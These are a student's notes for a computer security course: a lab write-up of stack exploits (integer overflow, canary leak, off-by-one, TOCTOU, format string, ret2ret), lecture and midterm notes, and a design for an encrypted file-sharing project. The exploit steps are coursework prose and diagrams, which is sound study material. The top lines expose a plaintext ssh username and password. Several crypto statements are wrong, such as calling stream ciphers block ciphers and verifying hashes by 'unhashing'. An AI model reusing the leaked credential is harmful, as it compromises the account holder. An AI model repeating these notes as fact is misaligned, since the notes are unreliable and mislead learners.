# [CS161] Lectures + Readings

# CS161 ssh login

cs161-ali
u4r2g5HJ65

# Project 1 Writeup - Nathan Liu

## Notes

- one address is 4 bytes = a word
- 16 bytes in one line

# Question 1 Remus

## Notes

eip → 0xffffd98c

- saved eip → RIP function
    - 4 = 0xffffd990
    - edp → 0xffffd988
- saved edp → SFP function

# Question 2 Spica

## Main Idea

The code is vulnerable because integer overflow from putting a unsigned integer into a signed integer causing an overflow from the fread function and lets us write into after the msg allowed bytes. I insert the SHELLCODE on the stack RIP main and overwrite it with SHELLCODE.

![Image.png](%5BCS161%5D%20Lectures%20+%20Readings.assets/Image.png)

## Magic Number

I first determined the address of msg to be (0xffffd8a8) and RIP display to be (0xffffd93c) and SFP display to be (0xffffd938) and using break point at line 22. By doing this I learn that the msg is 128 bytes then the next address to SFP display then address after is RIP display, both 4 bytes each.

![Image.png](%5BCS161%5D%20Lectures%20+%20Readings.assets/Image%20(2).png)

![Image.png](%5BCS161%5D%20Lectures%20+%20Readings.assets/Image%20(3).png)

## Exploit Structure

**Stack Diagram**

```python
RIP (return instruction pointer) main ← saves code location
SFP (saved framed pointer) main ← top of frame
padding
char path*
RIP display ← 4 bytes: 0xffffd93c
SFP display ← 4 bytes: 0xffffd938
msg[128] ← 128 bytes
int8_t size
FILE *file
size_t
```

1. Write the byte '\xff' to read as negative number.
2. Write 'A' as garbage until RIP.
3. Once at RIP then add 4 bytes to place above the RIP.
4. Now above RIP, place SHELLCODE.

## Exploit GDB Output

When I ran GDB after exploit and got:

![Image.png](%5BCS161%5D%20Lectures%20+%20Readings.assets/Image%20(4).png)

# Question 3 Polaris

## Main Idea

The code is vulnerable because of stack smashing, since gets(c.buffer) does not have a boundary check. However, we were told that a canary was blocking a path to the RIP from buffer. I wrote a program that stored the canary address wrote over with garbage 'A' then placed the canary back so when the program does a check does not cause an ERROR. 

## Magic Number

I first determined c.buffer size of 16 bytes, then the canary being the next 4 bytes. The canary values change every iteration so we recognize the change and can mark the canary, find some padding then find the static SFP (0xffffd978) and RIP (0xffffd96c) values.

![Image.png](%5BCS161%5D%20Lectures%20+%20Readings.assets/Image%20(5).png)

![Image.png](%5BCS161%5D%20Lectures%20+%20Readings.assets/Image%20(6).png)

## Exploit Structure

**Stack Diagram**

```python
RIP main
SFP main
Canary main
RIP dehexify ← 0xffffd96c + 4 = 0xffffd970: 0x08049341
SFP dehexify ← 0xffffd978
Canary dexehify ← 0xa4602e87 (0x6d708d28) ← changes      0x0804d020
buffer ← 0x00000000      0x00000000      0xffffdfe1      0x0804cfe8
answer ←
i ← 4 bytes
j ← 4 bytes
```

1. Since we know c.buffer is 16 bytes , the canary of 4 bytes immediately follows after. Additionally since we know that printf reads until a terminating character, we add '\x\n' which causes the terminating character to read as a hexadecimal value.
2. We then add a p.recv so return the values of the canary address.
3. We then use p.send to fill up c.buffer then add the canary back then add garbage again to fill till the canary. Then once we hit RIP address we add 4 to then place the SHELLCODE.
4. Then add a terminating character so the string ends.

## Exploit GDB Output

When I ran GDB after exploit and got:

![Image.png](%5BCS161%5D%20Lectures%20+%20Readings.assets/Image%20(7).png)

# Question 4 Vega

## Main Idea

The code is vulnerable because a off-by-one error vulnerability, since the code is allowing over 64 bytes of data so we can write after. In this question our SHELLCODE is displayed as a environment variable above the stack. In GDB, we find out SHELLCODEs address to 

## Magic Number

I first determined the buf address being 64 bytes and the SHELLCODE address.

![Image.png](%5BCS161%5D%20Lectures%20+%20Readings.assets/Image%20(8).png)

buf address ← 0xffffd8b0

![Image.png](%5BCS161%5D%20Lectures%20+%20Readings.assets/Image%20(9).png)

SHELLCODE address

![Image.png](%5BCS161%5D%20Lectures%20+%20Readings.assets/Image%20(10).png)

## Exploit Structure

**Stack Diagram**

```python
argv[1]
argc
RIP main
SFP main
argv[1]
RIP dis
SFP dis
in
RIP invoke
SFP invoke
buf
input
buf
RIP
```

1. Pass in print(2) to argc to pass the return 1.
2. Turn the SHELLCODE into a string.
3. XOR every address so when run through the code gets XOR back to normal in the code.
4. buffer starting address least significant byte, XOR so when copied to converts back to normal byte.
5. Input 'A' two times to change pointer to nothing then add SHELLCODE address then fill up buf then flip the last byte with XOR.

![Image.png](%5BCS161%5D%20Lectures%20+%20Readings.assets/Image%20(11).png)

## Exploit GDB Output

When I ran GDB after exploit and got:

![Image.png](%5BCS161%5D%20Lectures%20+%20Readings.assets/Image%20(12).png)

# Question 5 Deneb

## Main Idea

The code is vulnerable because of a buffer overflow vulnerability due to how the API gets and returns. We exploit the file requirements by modifying the file after the file checks. This exploits the file length and we cna cause a buffer overflow by adding the garbage characters and SHELLCODE.

![Image.png](%5BCS161%5D%20Lectures%20+%20Readings.assets/Image%20(13).png)

## Magic Number

I first determined the buffer location.

buf address ← 0xffffd8f8 

0xffffd988 + 4 bytes → 0xffffd98c then run SHELLCODE by moving the RIP over 4 bytes to run the EIP

![Image.png](%5BCS161%5D%20Lectures%20+%20Readings.assets/Image%20(14).png)

## Exploit Structure

**Stack Diagram**

```cpp
RIP MAIN ← 4 bytes
SFP MAIN ← 4 bytes
RIP read_file ← 0xffffd98c: 0x804939c
SFP read_file ← 0xffffd988: 
char buf[128] ← 128 bytes ← restriction of 128 bytes or causes error + buffer
unsigned int bytes_to_read ← 4 bytes
int fd ← 4 bytes
signed size_t bytes ← 4 bytes
```

1. Open and write to a file that is able to pass the initial check.
2. Make sure we are able to pass file check by going pass the print line.
3. In the write, we edit the file after the file size check and implant our SHELLCODE + garbage code of the rest of the file size minus the SHELLCODE size then address.

![Image.png](%5BCS161%5D%20Lectures%20+%20Readings.assets/Image%20(15).png)

## Exploit GDB Output

When I ran GDB after exploit and got:

![Image.png](%5BCS161%5D%20Lectures%20+%20Readings.assets/Image%20(16).png)

# Question 6 Antares

## Main Idea

My code is vulnerable because of a printf vulnerability. The ability to write into printf allows our buff values to be SHELLCODE and change the address to implant into the RIP calibrate.

## Magic Number

I first determined the address of our SHELLCODE from the argv values giving the address of the SHELLCODE and once we step into the address we can recognize the SHELLCODE matches the values of the given values that SHELLCODe should be. Additionally, we can later confirm the address of the RIP calibrate by looking at the stack.

SHELLCODE address ← 0xffffdad0 → 0xffff + dad0 = 2 bytes + 2 bytes

![Image.png](%5BCS161%5D%20Lectures%20+%20Readings.assets/Image%20(17).png)

![Image.png](%5BCS161%5D%20Lectures%20+%20Readings.assets/Image%20(18).png)

## Exploit Structure

**Stack Diagram**

```cpp
argv = 0xffffd9b4
argc = 2
RIP main
SFP main
char buf[128] ← 0xffffd8a0
&buf
RIP calibrate ← 0xffffd88c
SFP calibrate ← 0xffffd888
FILE f* ← 4 bytes
&buf ← 0xffffd8a0 ← 4 bytes
RIP printf(buf) ← printf readings the bytes above it
SFP printf(buf)
```

1. payload is the entire string to be put into the buffer.
2. we add 4 bytes to be read by the %u then the first half of the calibrate address bytes.
3. we add another 4 bytes to be read by another %u then add the second half the the calibrate address bytes.
4. next we add %c fifteen times which will skip stack of the variables and the calibrate SFP and RIP to reach the buffer.
5. inside the buffer, we then add the the first half of SHELLCODE then the second half of SHELLCODE minus the amount of characters added in payload.

![Image.png](%5BCS161%5D%20Lectures%20+%20Readings.assets/Image%20(19).png)

![Image.png](%5BCS161%5D%20Lectures%20+%20Readings.assets/Image%20(20).png)

![Image.png](%5BCS161%5D%20Lectures%20+%20Readings.assets/Image%20(21).png)

## Exploit GDB Output

When I ran GDB after exploit and got:

![Image.png](%5BCS161%5D%20Lectures%20+%20Readings.assets/Image%20(22).png)

# Question 7 Rigel

## Main Idea

The code vulnerability is based around ret2ret and buffer overflow, but we use nop sled and SHELLCODE to pass the ASLR. Since we are given both the canary and printf addresses we can locate other parts of the program by relative addressing. Since we know after printf is a +41 till the return statement, we can use the return statement to give the next address for the next item in the stack since the stack changes location order during every iteration by ASLR.

## Magic Number

I first determined the location of the canaries from the relation of the printf location which are both given to us in the program codes. By using GDB, we can find the last location of printf to find the next location address.

From printf we are given +41 to the printf return

![Image.png](%5BCS161%5D%20Lectures%20+%20Readings.assets/Image%20(23).png)

## Exploit Structure

**Stack Diagram**

```cpp
argv
argc
RIP main
SFP main
canary main
err
err_ptr
err_ptr
RIP secure_gets
SFP secure_gets
canary secure_gets
buf[256]
int ret
&buf
RIP printf
SFP printf
```

1. To pass NX grab using p.recvline.
2. buf[256] minus SHELLCODe to figure out how many nop to add in buf.
3. Add SHELLCODE and add canary back.
4. After canary, fill up secure_gets SFP and RIP.
5. Then add the address of the return instruction of printf then add 41 to get the next ret instruction pointer.
6. We then do a buffer overflow to fill up nops and use the 256 minus SHELLCODE to fill up the entire buffer.
7. Then put the canary back, then garbage characters again then the address of printf ret.

## Exploit GDB Output

When I ran GDB after exploit and got:

![Image.png](%5BCS161%5D%20Lectures%20+%20Readings.assets/Image%20(24).png)

# Lecture 1 - Introduction and Security Principles (1/21)

Don't Rely on Security Through Obscurity → just because you think they do not know, assume they do know

![Image.png](%5BCS161%5D%20Lectures%20+%20Readings.assets/Image%20(25).png)





# Lecture 2 - x86 Assembly and Call Stack (1/23)

Hexadecimal → 0x

Binary → 0b

![Image.png](%5BCS161%5D%20Lectures%20+%20Readings.assets/Image%20(26).png)

# Lecture 3 - Memory Safety Vulnerabilities I (1/26)

## **Stack Direction in C**

The direction a stack grows depends on the architecture and compiler, not the C standard itself. On most modern systems (x86/x64 - Linux, Windows, macOS), the call stack **grows downward** in memory, meaning the stack pointer moves toward lower memory addresses as you call more functions.

However, when discussing stack writes in the context of data structures (like with `gets()`), the direction can be visualized differently:

- **Conceptually**: Stack operations add to the "top" of the stack (LIFO - Last In, First Out)
- **In memory**: On x86 systems, this typically means writing to progressively lower addresses as the stack grows

The key point: stack direction is architecture-dependent and determined by your compiler's ABI (Application Binary Interface), not by C itself. You can write a C program to detect your system's stack direction by comparing memory addresses of local variables in nested function calls.

## Buffer Overflows Vulnerabilities 

- overflow of characters/information that would cause break in line boundaries
- stack smashing
- memory-safe code

**gets()** → writes information till reaches a "\n"

- stack grows downward, so if no boundary checking then an attacker can write own information
- better is **fgets()** ← sets character limit

![Image.png](%5BCS161%5D%20Lectures%20+%20Readings.assets/Image%20(27).png)

## Stack Smashing

- adding characters to the replace the RIP ← the return code
- SHELLCODE → malicious code inserted by attacker into memory

![Image.png](%5BCS161%5D%20Lectures%20+%20Readings.assets/Image%20(28).png)

## Integer Overflow Vulnerabilities

- size_t → unsigned integer → 0 to 32 million bits
- int → signed integer → -16 million to 16 million bits

# Lecture 4 - Memory Safety Vulnerabilities II (1/28)

## Format String Vulnerabilities

printf() Vulnerability

- ex: `printf("One %s costs %d", fruit, price)`
- printf is a function so has a RIP and SFP

fgets() Vulnerability

- specifies buffer size, preferred over gets()

%n is lwk confusing

- the next argument as a pointer and writes the number of bytes printed so far to the address
    - all the written bytes into the variables address

```cs
void vulnerable(void) {
  char buf[16];
  char str[12];
  fgets(buf, 16, stdin);
  printf(buf); // prints 16 bytes of char
}

input: "0xdeadbeef %94c %c %c %n"
chars used: 4		  	4		2		2		2
bytes:			4				94	1		1		0  //100 bytes is pointed by using %n
```



# Lecture 5 - Mitigating Memory Safety Vulnerabilities (1/30)

Why use memory safe languages over languages like C/C++?

- performance ← myth
- legacy code ← migrating to new language takes a lot of time



## Writing Memory-Safe Code

- Defensive Programming
- Use safe libraries
- precondition, postconditions, invariantes

![Image.png](%5BCS161%5D%20Lectures%20+%20Readings.assets/Image%20(29).png)

## Building Secure Software / Systems

- Bug-finding tools
- Code review
- Vulnerability scanning
- Penetration testing → pay someone to break your code
- Fuzz testing → random inputs
- Check library safety

## Putting Together an Attack

![Image.png](%5BCS161%5D%20Lectures%20+%20Readings.assets/Image%20(30).png)

## Exploit Mitigations (code hardening)

- Mitigation: Non-Executable Pages
    - choosing specific lines to execute
    - prevents code injection
    - **Impact**: When a processor tries to run code from a "no-execute" marked page, it throws an access violation, usually causing the application to crash rather than allow malicious execution.
    - **Limitations**: It does not protect against "return-to-libc" or Return Oriented Programming (ROP) attacks, which reuse existing executable code rather than injecting new code
    - subverting

![Image.png](%5BCS161%5D%20Lectures%20+%20Readings.assets/Image%20(31).png)

![Image.png](%5BCS161%5D%20Lectures%20+%20Readings.assets/Image%20(32).png)

- Mitigation: Stack Canaries
    - Checks if the code is changed, every iteration of the run the canary value changes
    - A canary value is unique every time the program runs but the same for all functions within a run
    - A canary value uses a null byte as the first byte to mitigate string-based attacks
    - subverting

![Image.png](%5BCS161%5D%20Lectures%20+%20Readings.assets/Image%20(33).png)

- Mitigation: Pointer Authentication
    - subverting

![Image.png](%5BCS161%5D%20Lectures%20+%20Readings.assets/Image%20(34).png)

- Mitigation: Address Space Layout Randomization (ASLR)
    - random address start for each layer of stack
    - put each segment of memory in a different, random location each time the program is run

![Image.png](%5BCS161%5D%20Lectures%20+%20Readings.assets/Image%20(35).png)

![Image.png](%5BCS161%5D%20Lectures%20+%20Readings.assets/Image%20(36).png)

# Lecture 6 - Intro to Cryptography (2/2)

## What is Cryptography?

- securing communication and computation against adversarial behavior
1. Setting?
    - Symmetric Key (secret-key crypto)
        - Two people share a secret key
    - Asymmetric Key (public-key crypto)
1. Protecting?
    - Confidentiality (encryption)
    - Authenticity / Integrity (message auth codes or digital signatures)

![Image.png](%5BCS161%5D%20Lectures%20+%20Readings.assets/Image%20(37).png)

Kerckoff's Principle → a system should still be secure if the algorithm is know, but the secret key is hidden

- easier to change keys than change algorithm

One-Time Pad (OTP) → used one time key (must be actually random not computer generated), know by sender/receiver XOR key with message and XOR back

# Lecture 7 - Pseudorandom Functions and Block Ciphers (2/4)

CPA Secure → the attacker cannot get any information from the message, must be 50% or less probability for the attacker to break encryption to be CPA Secure

Pseudorandom Function (PRF) → efficient deterministic algorithm and leaves no statistical pattern

- Block Cipher (pseudorandom permutation) → deterministic symmetric key encryption that breaks data into blocks
    - AES → block size: 128 bits

# Lecture 8 - Block Cipher Modes of Operation (2/6)

Truly Random Function vs Pseudorandom Function

- TRF → theoretically infinite lookup table, perfectly random
- PRF → practical secret key, deterministic

PRF (pseudorandom function)

- completely random key to based on secret key
- when only information is one way or direction, MACs (Message Authentication Codes)
- not guaranteed reversible

PRP (pseudorandom permutation)

- bijection → encrypt and decrypt with same secret key
- guranteed reversible
- block cipher
    - perfectly reversible, encrypts blocks of data, AES
    - a set fixed length of data to encrypt/decrypt

Block Cipher → breaks plaintext into blocks, does encryption block by block in parallel

- requires padding

Stream Cipher → bit by bit encryption, takes longer

- requires no padding

Counter-Mode Encryption (CTR)

- nonce + counter, never reuse secret key
    - nonce → unique number that never changes, can be public
    - counter → every iteration different number
    - both used for unique encryption in AES
- fixed encryption length (256 or 128 bits), would have to try every combination to break
- can encode and decode sequentially, stream cipher

OTP (One-time Pad)

- truly random bits, never reused secret key
- perfectly secret, unbreakable by computers
- encryption secret key must be same size as encryption (becomes impractical, so theoretical)

Cipher-Block Chaining Mode (CBC)

- encryption depends on previous blocks, sequential encode and decode
- practical and faster, can encode and decode in parallel
- uses padding, block cipher



Secret Key Cryptography (Symmetric Encryption)

|             | Block Cipher: Cipher-Block Chaining Mode (CBC)                                                                                                                 | Stream Cipher: Counter-Mode (CTR) ← modern                                                                                                                                                         |
| ----------- | -------------------------------------------------------------------------------------------------------------------------------------------------------------- | -------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| Description | process data in fixed chunks, requires padding, requires previous data to be encrypted first<br/>- IV ← completly random, determines all blocks<br/>- chaining | process data sequentially, requires no padding<br/>Nonce + Counter used to create secret key<br/>- Nonce: fixed bit integer<br/>- Counter: every encryption uses plus one counter                  |
| Algorithm   | Pseudorandom Permutation (PRP): encrypt and decrypt same secret key<br/>- reversible<br/>- AES                                                                 | Pseudorandom Function (PRF): sending encryption one way using the same shared secret key<br/>- used in HMACs, CTR<br/>- cannot be decrypted, used for verification<br/>- must be same size as data |
| Notes       | PRP used in AES and CBC<br/>old way, sequential                                                                                                                | PRF used in MACs and CTR<br/>more modern, block by block                                                                                                                                           |

- all PRPs are PRFs, but not all PRFs are PRPs
- a stream cipher is a block cipher

# Lecture 9 - Collision-resistant Hash Functions (2/9)

Cryptographic Hash Function → deterministic hash function, n-bit hash and outputs n-bits (etc SHA-256)

- any hash, collisions are bound to happen
    - two files can have the same hash is a collision
- if want to find out reverse hash, share hash key
- can be brute forced

Hash Functions

- SHA-2 (family of hash functions) → most popular 256, 384, and 512 bits hashes

Collision-Resistant Hash Function (CRHF) → means mathematically impossible for collisions to happen

- File Authentication → hash file, send file to cloud/database and save hash locally, retrieve file back and check if hash matches by unhashing
- Merkle-Damgard Construction → big CRHF with padding using block cipher hashing
- One-way Function →
    - hash passwords and save locally, when entering a password check if hashed password matches hashed saves

# Lecture 10 - Message Authentication Codes (2/11)

Message Authentication Code → tamper-evident seal to prove message was not tampered

- **symmetric** secret key, must be shared before hand
- integrity → not tampered message
- authenticity → proof came from the sender
- does not protect confidentiality
- MACAlgorithm(Key, Message) → returns TAG
- send TAG and message, verify with MACAlgorithm(Key, Message) that matches TAG

HMAC (Hash Message Authentication Codes)

- algorithm is a SHA-2 hash function
- blends secret key and hash together

CMAC (Cipher-based Message Authentication Codes)

- algorithm is a block cipher, but only uses the last block as verify TAG

GMAC (Galois Message Authentication Codes)

- AES-GCM
- polynomial mac

Building a MAC I (Collision Resistant Hash + PRF)

- hash plaintext into cipher text

Building a MAC II (Polynomial MAC)

- one-time secure, never reuse key
- TAG is a polynomial of message blocks
- m1 * x + m2 * x2 + m3 * x3 ...., x is the key and m is message block

# Lecture 11 - Authenticated Encryption (2/13)

Encryption gives no integrity

Use different independent key for cipher text and MAC

Authenticated Encryption (AE) → provides confidentiality and integrity

- golden standard for encryption, cryptographic framework
- hiding and verifying data

Encrypt and MAC

- encrypt and mac message separately with separate secret keys
- then combine cipher text + tag
- not always secure AE
- MAC tag can leak message

MAC then Encrypt 

- mac message with secret key
- combine message + tag
- encrypt message + tag to a new cipher text
- not always secure AE
- uses secret key to decrypt

MAC then Encrypt (decryption)

- cipher text decrypt, then given message + tag → untag to verify

Encrypt then MAC 👍👍👍

- encrypt message, then encrypt cipher text with MAC, returns TAG → then send cipher text + TAG
- always secure

Encrypt then MAC (decryption) 👍👍👍

- MAC the cipher text and verify the TAG ← make so that no need to run data until verify tag
- decrypt cipher text

Authenticated Encryption with Associated Data (AEAD)

- encrypt part of the message
- authenticate the whole message
- ex. AES-GCM 

# Lecture 12 - Key Exchange and Diffie-Hellman (2/18)

Public Key Exchange → agree on exchange secret without prior interaction

- the eavesdropper cannot know the secret message

Diffie-Hellman Key Exchange → allow to share a secret key over a insecure line

- used to share a secret key only, not information or message
```math
pk_B = g^B \ mod \ p
```
```math
pk_A = g^A \ mod \ p
```
```math
pk_{AB} = (g^A)^B \ mod \ p
```
- same secret key given to both people
- Discrete-log Problem → used in Diffie-Hellman Key Exchange
    - what makes Diffie-Hellman work bc mod logarithmic patterns are random

# Lecture 13 - Public-key Encryption (2/20)

Public Key Encryption → generate key pair (a secret and public key)

- public key given to anyone
- secret key saved to self to use to decrypt an incoming message from someone using the public key
- encrypt with public key, decrypt with private key
- ElGamal Encryption → a type of public key encryption but the public/secret key are changed every iteration

# Lecture 14 - Digital Signatures (2/23)

Digital Signatures → sign personal message with personal secret key, and can be proved with public key

- asymmetric
- not used to send messages, but mainly for verifiability

Trapdoor One-way Permutation → Easy to encrypt, hard to decrypt

- except with secret key you can decrypt easily



# Lecture 15 - Randomness and Crypto Implementation Bugs

text

# MIDTERM REVIEW

The scope of the midterm is as follows: **Lectures 1-15, Homeworks 1-4, Project 1, Discussions 0-6**.

![Image.png](%5BCS161%5D%20Lectures%20+%20Readings.assets/Image%20(38).png)

| **Algorithm / Concept** | **Primary Goal**                | **Key Type**                | **How It Locks (Encrypts / Signs)**                                                       | **How It Opens (Decrypts / Verifies)**                                                          | **Core Mathematical Engine**                          |
| ----------------------- | ------------------------------- | --------------------------- | ----------------------------------------------------------------------------------------- | ----------------------------------------------------------------------------------------------- | ----------------------------------------------------- |
| **One-Time Pad (OTP)**  | Perfect Secrecy                 | Symmetric (Pure Random)     | **Encrypts:** $Message \oplus Key$                                                        | **Decrypts:** $Ciphertext \oplus Key$                                                           | Pure bitwise XOR (No PRFs).                           |
| **AES-CBC**             | Confidentiality                 | Symmetric (Shared)          | **Encrypts:** Chunks data, XORs block 2 with ciphertext of block 1.                       | **Decrypts:** Reverses chunks sequentially.                                                     | Block Cipher (Requires padding).                      |
| **AES-CTR**             | Confidentiality                 | Symmetric (Shared)          | **Encrypts:** Creates noise stream via PRF(Nonce + Counter), XORs with message.           | **Decrypts:** Recreates identical noise stream, XORs with ciphertext.                           | Block Cipher converted to a Stream Cipher.            |
| **HMAC & PolyMAC**      | Authenticity & Integrity        | Symmetric (Shared)          | **Signs:** Mixes shared key with message to generate a Tag.                               | **Verifies:** Receiver generates their own Tag using the shared key and compares them.          | Hash Functions (SHA-256) or Finite Field Algebra.     |
| **AES-GCM (AEAD)**      | Confidentiality + Authenticity  | Symmetric (Shared)          | **Encrypts & Signs:** Hides data via CTR mode, simultaneously generates a tag via GMAC.   | **Decrypts & Verifies:** Recreates CTR stream to decrypt, recalculates tag to verify integrity. | CTR Mode + Polynomial MAC.                            |
| **Diffie-Hellman**      | Key Agreement                   | Asymmetric                  | **N/A** (Does not encrypt messages).                                                      | **N/A** (Just mixes public/private numbers to create a shared secret key).                      | Discrete Logarithm Problem (Modular Math).            |
| **ElGamal**             | Confidentiality (Probabilistic) | Asymmetric (Public/Private) | **Encrypts:** Masks message using the Receiver's Public Key and a temporary key.          | **Decrypts:** Unmasks message using the Receiver's Private Key.                                 | Discrete Logarithm Problem (Clock Math).              |
| **RSA (Encryption)**    | Confidentiality (Key Transport) | Asymmetric (Public/Private) | **Encrypts:** Locks the message (usually an AES key) using the **Receiver's Public Key**. | **Decrypts:** Unlocks the message using the **Receiver's Private Key**.                         | One-Way Trapdoor Permutation (Integer Factorization). |
| **Digital Signatures**  | Authenticity & Non-Repudiation  | Asymmetric (Public/Private) | **Signs:** Locks the hash of the message using the **Sender's Private Key**.              | **Verifies:** Unlocks the hash using the **Sender's Public Key**.                               | One-Way Trapdoor Permutation (Run in reverse).        |

| **Vulnerability**                        | **Core Concept**                                                                                      | **How It Is Exploited**                                                                                                                             | **How to Fix / Prevent It**                                                                                              |
| ---------------------------------------- | ----------------------------------------------------------------------------------------------------- | --------------------------------------------------------------------------------------------------------------------------------------------------- | ------------------------------------------------------------------------------------------------------------------------ |
| **Stack Smashing / Buffer Overflow**     | Writing more data into a fixed memory block than it was built to hold.                                | Attackers overflow the buffer to overwrite the "Return Address," forcing the program to execute their malicious code instead of its normal routine. | Use bounds-checking functions (like `strncpy`) and enable compiler protections like Stack Canaries.                      |
| **Format String**                        | Passing raw user input directly into a formatting function (like `printf`).                           | Attackers input specifiers (like `%x` or `%n`) to trick the program into leaking sensitive memory or writing over critical memory addresses.        | Always hardcode the format string and pass the input as an argument (e.g., `printf("%s", input)`).                       |
| **Integer Conversion**                   | The program misunderstands the mathematical size or "sign" (positive/negative) of a number.           | Attackers bypass security checks using negative numbers (like `-1`), which the system later dangerously misinterprets as a massive positive number. | Strictly validate numerical boundaries and be incredibly careful when casting between signed and unsigned types.         |
| **Time-of-Check / Time-of-Use (TOCTOU)** | A race condition where a resource changes between the safety check and the actual use.                | Attackers use a script to swap a safe file for a malicious shortcut in the millisecond window *after* the check but *before* the use.               | Use atomic operations (which lock the resource during the process) or evaluate open file handlers instead of file names. |
| **Off-by-One**                           | A logic error in a loop (e.g., using `<=` instead of `<`) that writes exactly one extra byte of data. | That single overflowing byte corrupts adjacent memory (like a frame pointer), which is often just enough to alter the program's execution flow.     | Perform rigorous code reviews and strictly audit the boundaries of array indexes and loops.                              |



# Lecture 16 - Introduction to the Web



text

# Project 2 Design Doc

# Encrypted File Sharing System Design

## Data Structures

```go
User struct {
  Username string
  Password string
  PKE[] bytes (public key) // <- sent to keystore
  SKE[] bytes (secret key) // <- saved locally
  PSK[] bytes (public signing key) // <- sent to keystore
  SSK[] bytes (secret signing key) // <- saved locally
  Files[] // <- pointers to files UUID (symmetric)
}
```

```go
File struct {
  Username string // <- who is the owner username
  Shared[] string // <- who is allowed to view file
  Content messages // <- pointer to first message in messages class
}
```

```go
Message struct {
  Message string // <- message of string, has max length
  NextMessage* node // <- pointer to next message, linked list
}
```

```go
Invitation struct { // <- encrypted self using SSK, verify sent invitation from right person
  FilePtr File // <- UUID ptr to File location, dependent on owner's secret key
  SSKey[] bytes// <- User secret key
  MACKey[] bytes// <- verify from correct user, using SSKey
}
```

```go
FileManager struct {
  FilePtr File // <- dependent on owner's secret key
  FileKey[] bytes // <- unique key with file and dependent on file owner (random)
  SharedUsers[] Users // <- list of allowed access from users
}
```

## Design Questions

**Datastore**: Store only authenticated-encrypted (encrypt-then-HMAC/signature) records at UUIDs that don’t reveal secrets (random or secret-derived), and verify integrity before decrypting/using anything.

**Datastore Adversary:** Store only authenticated-encrypted (encrypt-then-HMAC/signature) records at UUIDs that don’t reveal secrets (random or secret-derived), and verify integrity before decrypting/using anything.

## User Authentication

### `InitUser(username string, password string)`

Reject empty usernames and generate public key encryption or datastore keypairs, then store the public keys in keystore, but error if they already exist.

Then store a random salt in Datastore and derive `UserKey = Argon2Key(password, salt, 16)`with purpose separated enc and MAC keys via `HashKDF`. 

Encrypt  a `UserRootRecord` containing `NSKey` and the private keys and store it at a **deterministic** `userRootUUID`.

### `GetUser(username string, password string)`

Fetch the salt and derive `UserKey`

Then fetch the user root record and verify its HMAC before decrypting, returning an error on missing data, wrong password, or tampering. 

On success, reconstruct the `User` object from the decrypted record, and later operations always read needed Datastore.

## File Storage and Retrieval

### `StoreFile(filename string, content []byte)`

Compute `namePtr = uuid.FromBytes(HMAC(NSKey, filename)[:16]).`

Open the encrypted `NamespaceEntry` at `namePtr`

IF it exists then open the user’s `AccessRecord` to obtain `(FileKey, HeadPtr)` or create them if the file is new.

For a new file, create a fresh `AccessRecord` (random `AccessPtr`), a fresh `FileHeader` (random `HeadPtr`), and write a reverse linked chain of encrypted `FileBlock`s for the content then store `NamespaceEntry{AccessPtr}` at `namePtr`. 

For an overwrite, write a new block chain for the new content and update only the constant size encrypted `FileHeader` to point its `Tail` at the new tail block.

### `LoadFile(filename string)`

Compute `namePtr`, open `NamespaceEntry → AccessPtr`

Then decrypt the `AccessRecord` to get `(FileKey, HeadPtr)` and read the encrypted `FileHeader` at `HeadPtr`. 

Traverse the reverse-linked `FileBlock` chain from `Tail` to `uuid.Nil`, verifying HMAC and decrypting each block under keys derived from `FileKey`. 

Return an error if any required UUID is missing or corrupt or any verification fails, otherwise return the reconstructed plaintext.

### `AppendToFile(filename string, content []byte)`

Resolve `filename` via `namePtr `to` NamespaceEntry `to` AccessRecord to FileHeader` to obtain the current `Tail`. 

Create one new encrypted `FileBlock{Data=appendBytes, Prev=oldTail}` at a fresh random UUID and `DatastoreSet` it. 

Update only the encrypted `FileHeader`’s `Tail` to the new block UUID and `DatastoreSet` the header so bandwidth scales with `len(appendBytes)` plus a small constant.

## File Sharing and Revocation

Relevant Client API Methods: CreateInvitation, AcceptInvitation, RevokeAccess

### `CreateInvitation(filename string, recipientUsername string)`

Verify `recipientUsername` exists by `KeystoreGet()`

Then resolve `filename` to the senders `(FileID, FileKey, HeadPtr)` via their `AccessRecord`. 

Create a fresh random `AccessPtr` for the recipient and store an `AccessRecord` payload encrypted to the recipients public key encryption and signed by the sender’s DS key

Then store a signed `InvitationObject` at random `invitationPtr` pointing to that `AccessPtr` (including the current revocation epoch for validity). 

IF the sender is the owner (or if your design tracks it)

Also update the encrypted `ShareTree` referenced by the file header to record the sharing edge for later downstream revocation.

### `AcceptInvitation(senderUsername string, invitationPtr uuid.UUID, filename string)`

Fail IF `namePtr` for the chosen filename already exists

Then fetch the `InvitationObject` at `invitationPtr` and verify its signature using `KeystoreGet(sender+"/ds")`. Check the invitation is still valid by comparing its epoch against the current `RevocationRecord` for that `FileID,`error if revoked. 

Then store `NamespaceEntry{AccessPtr}` at `namePtr` encrypted under `NSKey`. After acceptance, all future operations on the recipient’s chosen filename work by following `NamespaceEntry → AccessRecord → HeadPtr/FileKey`.

### `RevokeAccess(filename string, recipientUsername string)`

Resolve `filename` in the owner’s namespace to get `FileID`, current `HeadPtr`, and the `ShareTree` that identifies the revoked subtree and the non-revoked users’ `AccessPtr`s. 

Increment the `RevocationRecord` epoch (invalidating outstanding invitations) and create a fresh new `HeadPtr`

Then write a new encrypted `FileHeader` at `HeadPt`. Overwrite only the **non-revoked** users’ `AccessRecord`s to point to `HeadPtr` and stop updating any UUIDs reachable from revoked users, so they can’t read, tamper undetected, or poll to learn when future updates occur.

## Diagram

User

```go
UUID: not stored
Username
NSKey
Encryption: none needed, login fails if tampered
```

Message

```go
UUID: uuid.FromBytes(Hash([]byte("userroot"||username))[:16]) // <- deterministic
NSKey
Encryption:
SymEnc, Key = HashKDF(Argon2Key(password, salt, 16), "ur-enc")[:16]
HMAC, Key = HashKDF(Argon2Key(password, salt, 16), "ur-mac")[:16]
```

File

```go
UUID: uuid.New() // random
- pointer(s) to file contents
- any constant-size file metadata needed to find the latest content
Encryption:
Message using HMAC, Key = HashKDF(FileKey, "file-mac")[:16]
```

FileManager

```go
UUID: HeadPtr = uuid.New() // random
HeadPtr
FileKey
ShareTreePtr
Encryption:
Message using SymEnc, Key = HashKDF(FileKey, "fm-enc")[:16]
```

Invitation

```go
UUID: HeadPtr = uuid.New() // random
AccessPtr
Sig
Encryption: None
```

## NOTES

Username + Password (getUser) → encrypted → datastore/keysore → return information back to getUser (stored locally)

User Login using getUser → create public/secret keys

- root keys + personal datastore saved into local memory
- cannot rely on local memory (temporary), so must be saved in datastore/keystore

